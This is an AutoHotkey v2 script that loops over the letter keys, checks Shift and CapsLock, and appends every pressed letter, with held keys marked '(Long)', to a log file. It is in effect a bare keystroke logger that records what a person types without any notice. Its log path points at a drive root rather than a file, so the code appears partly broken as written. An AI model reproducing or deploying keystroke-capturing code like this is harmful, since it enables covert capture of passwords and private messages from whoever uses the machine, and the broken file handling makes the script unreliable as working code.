#Requires AutoHotkey v2.0

pathLogFile := "C:\"
maxLenghtForLine := 120
alphabet := ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u',
    'v', 'w', 'x', 'y', 'z']

OpenTheFile() => FileOpen(pathLogFile, 'rw', "UTF-8")

WriteLog(writeLetter) {

    logFile := OpenTheFile()
    logLine := logFile.ReadLine()
    while (maxLenghtForLine < StrLen(logLine)) {
        logLine := logFile.ReadLine()
        if (logLine = "") {
            logFile.Write("`n")
            break
        }
    }
    logFile.Write(writeLetter)

    if ( not KeyWait(writeLetter, 'L T0.6')) {
        logFile.Write("(Long) ")
        logFile.Close()
        KeyWait(writeLetter, 'L')
        return
    }

    logFile.Close()
}

CheckLetter(letter) {
    if (Integer(GetKeyState(letter, 'P')))
        return 3
    return 0
}

CheckShift() {
    checker := Integer(GetKeyState("Shift", 'P'))
    if (checker) {
        return -1
    }
    return 0
}

CheckLockState() {
    checker := Integer(GetKeyState("CapsLock", 'T'))
    if (checker) {
        return -1
    }
    return 0
}

ChecKeyboard() {
    for letter in alphabet {
        letterInput := CheckLetter(letter)

        shiftInput := CheckShift()
        lockInput := CheckLockState()

        total := letterInput + shiftInput + lockInput

        switch total {
            case 3:
                WriteLog(letter)
            case 1:
                WriteLog(letter)
            case 2:
                WriteLog(StrUpper(letter))
        }

    }
}

loop
    ChecKeyboard()